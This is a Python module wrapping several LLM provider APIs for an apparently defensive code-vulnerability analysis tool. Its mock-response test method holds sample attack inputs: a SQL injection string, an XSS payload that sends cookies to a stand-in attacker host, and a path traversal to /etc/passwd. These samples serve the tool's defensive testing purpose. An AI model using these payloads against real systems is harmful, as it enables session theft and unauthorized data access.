"""
Module for handling LLM model integration.
Provides a unified interface for different LLM backends.
"""

import os
import json
import logging
from typing import Optional, Dict, Any, List, Union

# Try to import various LLM libraries
try:
    import openai

    OPENAI_AVAILABLE = True
except ImportError:
    OPENAI_AVAILABLE = False

try:
    import anthropic

    ANTHROPIC_AVAILABLE = True
except ImportError:
    ANTHROPIC_AVAILABLE = False

try:
    import google.generativeai as genai

    GEMINI_AVAILABLE = True
except ImportError:
    GEMINI_AVAILABLE = False

logger = logging.getLogger(__name__)


class LLMModel:
    """
    Interface for interacting with LLM providers.
    Supports OpenAI, Azure OpenAI, Anthropic, and Gemini models.
    """

    def __init__(
        self,
        model_name: str = None,
        api_key: str = None,
        provider: str = None,
        config: Dict[str, Any] = None,
    ):
        """
        Initialize the LLM model.

        Args:
            model_name: Model identifier (e.g., "gpt-4", "claude-3-opus", "gemini-1.5-pro-latest")
            api_key: API key for the LLM provider
            provider: Force a specific provider ("openai", "azure", "anthropic", "gemini")
            config: Additional configuration options
        """
        self.config = config or {}

        # Determine provider from model name if not explicitly given
        self.provider = provider or self._detect_provider(model_name)

        # Set model name or use defaults
        if model_name:
            self.model_name = model_name
        else:
            # Default models by provider
            if self.provider == "openai":
                self.model_name = "gpt-4-turbo"
            elif self.provider == "azure":
                self.model_name = "gpt-4"
            elif self.provider == "anthropic":
                self.model_name = "claude-3-opus-20240229"
            elif self.provider == "gemini":
                self.model_name = (
                    "gemini-1.5-pro-latest"  # Or your preferred Gemini model
                )
            else:
                self.model_name = "gpt-4-turbo"  # Default to OpenAI

        # Set API key, first checking explicit param, then config, then env vars
        self.api_key = api_key or self.config.get("api_key")

        if not self.api_key:
            if self.provider == "openai":
                self.api_key = os.environ.get("OPENAI_API_KEY")
            elif self.provider == "azure":
                self.api_key = os.environ.get("AZURE_OPENAI_API_KEY")
            elif self.provider == "anthropic":
                self.api_key = os.environ.get("ANTHROPIC_API_KEY")
            elif self.provider == "gemini":
                self.api_key = os.environ.get(
                    "GOOGLE_API_KEY"
                )  # Standard name for Google API key

        # Initialize the appropriate client based on provider
        self._initialize_client()

        logger.info(
            f"Initialized LLM model {self.model_name} with provider {self.provider}"
        )

    def _detect_provider(self, model_name: str) -> str:
        """
        Detect the LLM provider from the model name.

        Args:
            model_name: Name of the model

        Returns:
            Provider name (openai, azure, anthropic, gemini, or fallback)
        """
        if not model_name:
            # Check available libraries and environment variables
            if GEMINI_AVAILABLE and os.environ.get("GOOGLE_API_KEY"):
                return "gemini"
            elif ANTHROPIC_AVAILABLE and os.environ.get("ANTHROPIC_API_KEY"):
                return "anthropic"
            elif OPENAI_AVAILABLE and os.environ.get("AZURE_OPENAI_API_KEY"):
                return "azure"
            elif OPENAI_AVAILABLE and os.environ.get("OPENAI_API_KEY"):
                return "openai"
            else:
                return "fallback"

        model_name = model_name.lower()

        if "gpt" in model_name:
            # Check for Azure-specific naming
            if "azure" in model_name:
                return "azure"
            return "openai"
        elif "claude" in model_name:
            return "anthropic"
        elif "gemini" in model_name:
            return "gemini"
        else:
            # Default to OpenAI if we can't determine
            return "openai"

    def _initialize_client(self):
        """Initialize the appropriate LLM client based on provider."""
        self.client = None

        if self.provider == "openai":
            if not OPENAI_AVAILABLE:
                logger.warning(
                    "OpenAI library not available. Install with: pip install openai"
                )
                return

            if not self.api_key:
                logger.warning(
                    "OpenAI API key not provided. Set OPENAI_API_KEY environment variable or provide in config."
                )
                return

            try:
                self.client = openai.OpenAI(api_key=self.api_key)
                logger.debug("OpenAI client initialized")
            except Exception as e:
                logger.error(f"Failed to initialize OpenAI client: {e}")

        elif self.provider == "azure":
            if not OPENAI_AVAILABLE:
                logger.warning(
                    "OpenAI library not available for Azure. Install with: pip install openai"
                )
                return

            if not self.api_key:
                logger.warning(
                    "Azure OpenAI API key not provided. Set AZURE_OPENAI_API_KEY environment variable or provide in config."
                )
                return

            # Get additional Azure configuration
            azure_endpoint = self.config.get("azure_endpoint") or os.environ.get(
                "AZURE_OPENAI_ENDPOINT"
            )
            azure_deployment = self.config.get("azure_deployment") or os.environ.get(
                "AZURE_OPENAI_DEPLOYMENT"
            )

            if not azure_endpoint or not azure_deployment:
                logger.warning("Azure OpenAI endpoint or deployment name not provided.")
                return

            try:
                self.client = openai.AzureOpenAI(
                    api_key=self.api_key,
                    api_version="2023-05-15",
                    azure_endpoint=azure_endpoint,
                )
                # Save deployment for later use
                self.azure_deployment = azure_deployment
                logger.debug(
                    f"Azure OpenAI client initialized with deployment {azure_deployment}"
                )
            except Exception as e:
                logger.error(f"Failed to initialize Azure OpenAI client: {e}")

        elif self.provider == "anthropic":
            if not ANTHROPIC_AVAILABLE:
                logger.warning(
                    "Anthropic library not available. Install with: pip install anthropic"
                )
                return

            if not self.api_key:
                logger.warning(
                    "Anthropic API key not provided. Set ANTHROPIC_API_KEY environment variable or provide in config."
                )
                return

            try:
                self.client = anthropic.Anthropic(api_key=self.api_key)
                logger.debug("Anthropic client initialized")
            except Exception as e:
                logger.error(f"Failed to initialize Anthropic client: {e}")

        elif self.provider == "gemini":
            if not GEMINI_AVAILABLE:
                logger.warning(
                    "Gemini library not available. Install with: pip install google-generativeai"
                )
                return

            if not self.api_key:
                logger.warning(
                    "Gemini API key not provided. Set GOOGLE_API_KEY environment variable or provide in config."
                )
                return

            try:
                genai.configure(api_key=self.api_key)
                self.client = genai.GenerativeModel(
                    self.model_name
                )  # Direct model instantiation
                logger.debug("Gemini client initialized")

            except Exception as e:
                logger.error(f"Failed to initialize Gemini client: {e}")

        else:
            logger.warning(f"Unsupported provider: {self.provider}")

    def generate(
        self, prompt: str, max_tokens: int = 2000, temperature: float = 0.0
    ) -> str:
        """
        Generate text from a prompt.

        Args:
            prompt: The input prompt
            max_tokens: Maximum tokens in the response
            temperature: Sampling temperature (0.0-1.0)

        Returns:
            Generated text string
        """
        if not self.client:
            logger.warning(f"No client available for provider {self.provider}")
            return "Error: LLM client not available. Check configuration and API keys."

        try:
            if self.provider == "openai":
                response = self.client.chat.completions.create(
                    model=self.model_name,
                    messages=[{"role": "user", "content": prompt}],
                    max_tokens=max_tokens,
                    temperature=temperature,
                )
                return response.choices[0].message.content

            elif self.provider == "azure":
                response = self.client.chat.completions.create(
                    model=self.azure_deployment,
                    messages=[{"role": "user", "content": prompt}],
                    max_tokens=max_tokens,
                    temperature=temperature,
                )
                return response.choices[0].message.content

            elif self.provider == "anthropic":
                response = self.client.messages.create(
                    model=self.model_name,
                    max_tokens=max_tokens,
                    temperature=temperature,
                    messages=[{"role": "user", "content": prompt}],
                )
                return response.content[0].text

            elif self.provider == "gemini":
                # Gemini uses a slightly different interface
                response = self.client.generate_content(
                    prompt,
                    generation_config=genai.types.GenerationConfig(
                        max_output_tokens=max_tokens, temperature=temperature
                    ),
                )

                if (
                    response.prompt_feedback
                    and response.prompt_feedback.block_reason is not None
                ):
                    return f"Error: Gemini blocked the request due to {response.prompt_feedback.block_reason}"

                if response.parts:
                    return response.parts[0].text
                else:
                    return "Error: No response from Gemini."

            else:
                return "Error: Unsupported LLM provider"

        except Exception as e:
            logger.error(f"Error generating text with {self.provider}: {e}")
            return f"Error: {str(e)}"

    def analyze_code(self, code: str, language: str = "python") -> Dict[str, Any]:
        """
        Analyze code for security vulnerabilities.

        Args:
            code: The code to analyze
            language: Programming language of the code

        Returns:
            Dictionary containing vulnerabilities found
        """
        # Create a prompt for code analysis
        prompt = f"""
        You are a security expert analyzing code for vulnerabilities.
        
        CODE:
        ```{language}
        {code}
        ```
        
        Analyze this code for security vulnerabilities. Be thorough but avoid false positives.
        For each vulnerability, provide:
        1. The vulnerability type
        2. The affected lines
        3. A clear explanation of the issue
        4. The potential impact
        5. A fix recommendation
        
        Format your response as JSON:
        {{
            "vulnerabilities": [
                {{
                    "type": "Vulnerability type",
                    "line": line_number,
                    "description": "Description of the issue",
                    "impact": "Potential impact",
                    "recommendation": "Fix recommendation"
                }},
                ...
            ],
            "summary": "Overall assessment of the code security"
        }}
        
        Return ONLY the JSON without any other text.
        """

        # Get the analysis from the LLM
        response = self.generate(prompt)

        # Parse the JSON response
        try:
            # Extract JSON from the response (in case model added extra text)
            import re

            json_match = re.search(r"(\{[\s\S]*\})", response)
            if json_match:
                json_str = json_match.group(1)
                result = json.loads(json_str)
            else:
                result = json.loads(response)

            # Ensure expected structure
            if "vulnerabilities" not in result:
                result["vulnerabilities"] = []
            if "summary" not in result:
                result["summary"] = "No detailed summary provided"

            return result

        except json.JSONDecodeError:
            logger.error("Failed to parse LLM response as JSON")
            # Return a structured result even on parsing failure
            return {
                "vulnerabilities": [],
                "summary": "Error: Failed to parse analysis results",
                "raw_response": response[
                    :1000
                ],  # Include truncated response for debugging
            }

    def generate_fix(self, vulnerability: Dict[str, Any], code: str) -> str:
        """
        Generate a fix for a detected vulnerability.

        Args:
            vulnerability: The vulnerability details
            code: The original code

        Returns:
            Fixed code
        """
        # Create a prompt for fix generation
        prompt = f"""
        You are a security expert tasked with fixing a vulnerability in the following code:
        
        VULNERABILITY:
        Type: {vulnerability.get('type', 'Unknown')}
        Line: {vulnerability.get('line', 'Unknown')}
        Description: {vulnerability.get('description', 'No description')}
        
        CODE:
        ```
        {code}
        ```
        
        Provide a fixed version of the code that addresses this vulnerability.
        Your solution should:
        1. Completely fix the security issue
        2. Maintain the original functionality
        3. Follow best practices for secure coding
        
        Return ONLY the fixed code without any explanation.
        ```
        [FIXED CODE HERE]
        ```
        """

        # Get the fix from the LLM
        response = self.generate(prompt)

        # Extract code from the response
        import re

        code_match = re.search(r"```(?:\w+)?\s*([\s\S]+?)\s*```", response)
        if code_match:
            return code_match.group(1)
        else:
            # Return the whole response if no code block is found
            return response

    def batch_generate(self, prompts: List[str]) -> List[str]:
        """
        Generate responses for multiple prompts in batch.

        Args:
            prompts: List of prompts to process

        Returns:
            List of generated responses
        """
        responses = []
        for prompt in prompts:
            responses.append(self.generate(prompt))
        return responses

    def generate_mock_response(self, prompt: str) -> str:
        """
        Generate a mock response for testing without an actual LLM.

        Args:
            prompt: The prompt that would be sent to the LLM

        Returns:
            Mock response text
        """
        # Extract key terms from the prompt to simulate relevant responses
        prompt_lower = prompt.lower()

        # Check for vulnerability types in the prompt
        if "sql injection" in prompt_lower:
            return """
            VULNERABILITY_TYPE: SQL Injection
            ENTRY_POINT: /login endpoint
            MALICIOUS_INPUT: ' OR 1=1 --
            IMPACT: Unauthorized access to user accounts
            SEVERITY: HIGH
            DESCRIPTION: The login endpoint directly concatenates user input into SQL queries without parameterization.
            """
        elif "xss" in prompt_lower:
            return """
            VULNERABILITY_TYPE: Cross-Site Scripting (XSS)
            ENTRY_POINT: /profile endpoint
            MALICIOUS_INPUT: <script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>
            IMPACT: Cookie theft and session hijacking
            SEVERITY: MEDIUM
            DESCRIPTION: User input from profile fields is rendered without proper HTML escaping.
            """
        elif "path traversal" in prompt_lower:
            return """
            VULNERABILITY_TYPE: Path Traversal
            ENTRY_POINT: /download endpoint
            MALICIOUS_INPUT: ../../../etc/passwd
            IMPACT: Unauthorized file access
            SEVERITY: HIGH
            DESCRIPTION: The file download function does not validate file paths properly.
            """
        elif "success:" in prompt_lower:
            # For simulation evaluation prompts
            return """
            SUCCESS: YES
            CONFIDENCE: 0.85
            REASONING: The input is not sanitized before being used in an SQL query, and there are no input validation checks. The payload would be executed directly in the database query.
            """
        elif "thought:" in prompt_lower or "direction:" in prompt_lower:
            # For ToT prompts
            return """
            THOUGHT: The login function uses string formatting to build SQL queries which is vulnerable to SQL injection.
            DIRECTION: Examine how the user input is handled before being used in the query.
            DIRECTION: Check if any input validation is performed on the username and password fields.
            DIRECTION: Look for parameterized query usage or sanitization functions.
            """
        else:
            # Generic mock response
            return "This is a mock response for testing purposes. In a real deployment, this would be an actual LLM-generated output relevant to the provided prompt."
